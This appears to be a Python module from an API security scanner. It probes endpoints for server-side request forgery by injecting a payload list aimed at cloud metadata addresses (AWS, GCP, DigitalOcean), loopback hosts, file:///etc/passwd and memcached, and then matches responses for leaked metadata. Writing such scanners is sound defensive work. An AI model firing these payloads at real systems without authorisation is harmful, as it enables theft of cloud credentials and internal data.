"""SSRF — Server Side Request Forgery (API7:2023)."""
import logging
from typing import List
from apistrike.modules._base import BaseModule
from apistrike.engine import Finding

log = logging.getLogger("apistrike.modules.ssrf")

SSRF_PAYLOADS = [
    "http://169.254.169.254/latest/meta-data/",          # AWS IMDS
    "http://169.254.169.254/latest/user-data/",
    "http://metadata.google.internal/computeMetadata/v1/",  # GCP
    "http://169.254.169.254/metadata/v1/",               # DigitalOcean
    "http://localhost/",
    "http://127.0.0.1/",
    "http://0.0.0.0/",
    "http://[::1]/",
    "http://internal-service.local/",
    "file:///etc/passwd",
    "dict://localhost:11211/stat",                        # Memcached
]

SSRF_PARAM_NAMES = ["url", "redirect", "next", "return", "callback",
                     "path", "uri", "src", "resource", "webhook",
                     "endpoint", "target", "fetch", "load", "proxy"]

IMDS_SIGNATURES = [
    "ami-id", "instance-id", "local-ipv4",              # AWS IMDS
    "computeMetadata", "serviceAccounts",                # GCP
    "root:x:", "bin:x:",                                 # /etc/passwd
]


class SSRFModule(BaseModule):
    OWASP_ID   = "API7:2023"
    OWASP_NAME = "Server Side Request Forgery"
    OWASP_URL  = "https://owasp.org/API-Security/editions/2023/en/0xa7-server-side-request-forgery/"
    CWE        = "CWE-918"

    def run(self, endpoints: list) -> List[Finding]:
        findings = []
        for ep in endpoints:
            if ep.method not in ("GET", "POST"):
                continue
            # Check query params
            for pname, pinfo in (ep.params or {}).items():
                if pname.lower() in SSRF_PARAM_NAMES:
                    findings += self._probe_ssrf(ep.path, ep.method, pname, via="query")
            # Check if path itself suggests a proxy / fetch endpoint
            path_lower = ep.path.lower()
            if any(k in path_lower for k in ("proxy", "fetch", "webhook", "redirect", "forward")):
                findings += self._probe_ssrf(ep.path, ep.method, "url", via="path_hint")
        return findings

    def _probe_ssrf(self, path: str, method: str,
                    param: str, via: str) -> List[Finding]:
        for payload in SSRF_PAYLOADS[:5]:   # limit to 5 to avoid noise
            if method == "GET":
                resp = self._get(path, params={param: payload})
            else:
                resp = self._post(path, json_body={param: payload})
            if resp is None:
                continue
            body = resp.text
            if any(sig in body for sig in IMDS_SIGNATURES):
                return [self._make_finding(
                    severity="CRITICAL",
                    endpoint=path, method=method,
                    description=(
                        f"SSRF confirmed on {path} via parameter '{param}': "
                        f"payload '{payload}' returned cloud metadata or sensitive "
                        "internal content in the response."
                    ),
                    evidence={
                        "param": param, "payload": payload,
                        "detection_method": via,
                        "status": resp.status_code,
                        "response_snippet": body[:400],
                    },
                    remediation=(
                        "Validate and sanitise all user-supplied URLs. "
                        "Use an allowlist of permitted domains/IP ranges. "
                        "Block requests to link-local (169.254.0.0/16) and loopback ranges. "
                        "Disable HTTP redirects in outbound requests."
                    ),
                    cvss=9.3,
                )]
            # Soft signal: IMDS address reached but no content match
            if resp.status_code == 200 and "169.254.169.254" in payload and len(body) > 20:
                return [self._make_finding(
                    severity="HIGH",
                    endpoint=path, method=method,
                    description=(
                        f"Potential SSRF on {path}: IMDS payload returned HTTP 200 "
                        f"with non-empty body ({len(body)} bytes). Manual verification needed."
                    ),
                    evidence={"param": param, "payload": payload,
                               "status": resp.status_code,
                               "response_length": len(body)},
                    remediation=(
                        "Block outbound requests to 169.254.0.0/16 at network and "
                        "application level. Enforce IMDSv2 on all EC2 instances."
                    ),
                    cvss=7.4,
                )]
        return []
